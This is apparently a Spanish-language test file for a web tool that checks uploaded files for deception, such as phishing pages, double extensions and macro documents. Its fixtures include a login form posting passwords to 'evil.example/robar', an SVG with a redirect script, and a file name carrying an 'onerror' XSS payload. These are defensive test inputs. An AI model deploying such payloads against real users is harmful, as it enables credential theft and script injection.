// EJECUTADO: código real de herramientas/verificador-archivos.html en DOM falso.
const test = require("node:test");
const assert = require("node:assert/strict");
const { cargar } = require("./cargar.js");

// Analiza un "archivo" (nombre + contenido) y devuelve lo que vería el usuario
function verificar(nombre, contenido) {
  const app = cargar("verificador-archivos.html");
  const bytes = typeof contenido === "string" ? new TextEncoder().encode(contenido) : Uint8Array.from(contenido);
  app.analizar(bytes, nombre, bytes.length);
  return { clase: app.ids.veredicto.className, texto: app.ids.veredicto.innerHTML, avisos: app.ids.avisos.innerHTML };
}

const LOGIN = '<html><body><form action="https://evil.example/robar"><input type="password"></form></body></html>';
const SVG = '<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://evil.example"</script></svg>';

for (const [nombre, contenido] of [["factura.html", LOGIN], ["factura.htm", LOGIN], ["pago.xhtml", LOGIN],
                                   ["recibo.shtml", LOGIN], ["aviso.mht", LOGIN], ["logo.svg", SVG]]) {
  test(nombre + ": nunca «sin señal de engaño»; ámbar con aviso de contenido activo", () => {
    const r = verificar(nombre, contenido);
    assert.doesNotMatch(r.texto, /sin señal de engaño/, r.texto);
    assert.equal(r.clase, "veredicto v-neutro");
    assert.match(r.texto, /contenido activo/);
  });
}
test(".mht: el veredicto lo nombra como página web empaquetada, no solo 'contenido activo'", () => {
  const r = verificar("aviso.mht", LOGIN);
  assert.match(r.texto, /página web empaquetada/);
  assert.match(r.texto, /página web COMPLETA/);
  assert.match(r.texto, /Microsoft Edge/);
});
test("control: un .txt sigue siendo neutro y coherente", () => {
  const r = verificar("notas.txt", "hola");
  assert.match(r.texto, /Coherente, sin señal de engaño/);
});
test("control: un .pdf auténtico sigue en verde con su aviso de contenido activo", () => {
  const r = verificar("doc.pdf", "%PDF-1.7\n");
  assert.equal(r.clase, "veredicto v-ok");
  assert.match(r.avisos, /contenido activo/);
});
test("control: un .html con un ejecutable dentro sigue en rojo", () => {
  const r = verificar("factura.html", [0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);
  assert.equal(r.clase, "veredicto v-mal");
});

// ---- A6: el nombre del archivo lo elige el atacante: se escapa ----
test("A6: un nombre con HTML no inyecta etiquetas (doble extensión y firma que no casa)", () => {
  const MZ = [0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00];
  for (const nombre of ["factura<img src=x onerror=alert(1)>.pdf.exe", "x.p<b>df", "informe.<i>x</i>"]) {
    const r = verificar(nombre, MZ);
    assert.doesNotMatch(r.texto + r.avisos, /<img|<b>df|<i>x/, nombre);
  }
  assert.match(verificar("factura<b>.pdf.exe", MZ).texto, /factura&lt;b&gt;\.pdf\.exe/);
});

// ---- B4: ramas que no tenían test ----
const MZ = [0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00];
const ZIP = (flags) => [0x50, 0x4b, 0x03, 0x04, 0x14, 0x00, flags, 0x00, 0, 0, 0, 0];
test("doble extensión peligrosa (factura.pdf.exe con un ejecutable dentro) → rojo, nombra el señuelo", () => {
  const r = verificar("factura.pdf.exe", MZ);
  assert.equal(r.clase, "veredicto v-mal");
  assert.match(r.texto, /aparenta ser un \.pdf/);
});
test("doble extensión no ejecutable (informe.pdf.txt) → aviso ámbar de doble extensión", () => {
  const r = verificar("informe.pdf.txt", "hola");
  assert.match(r.avisos, /Doble extensión/);
});
test("ZIP con el bit de cifrado → aviso de comprimido con contraseña; sin el bit, no", () => {
  assert.match(verificar("docs.zip", ZIP(0x01)).avisos, /protegido con contraseña/);
  assert.doesNotMatch(verificar("docs.zip", ZIP(0x00)).avisos, /protegido con contraseña/);
});
test("formato con macros (.docm, firma ZIP correcta) → aviso rojo de macros", () => {
  assert.match(verificar("contrato.docm", ZIP(0x00)).avisos, /Formato con macros/);
});
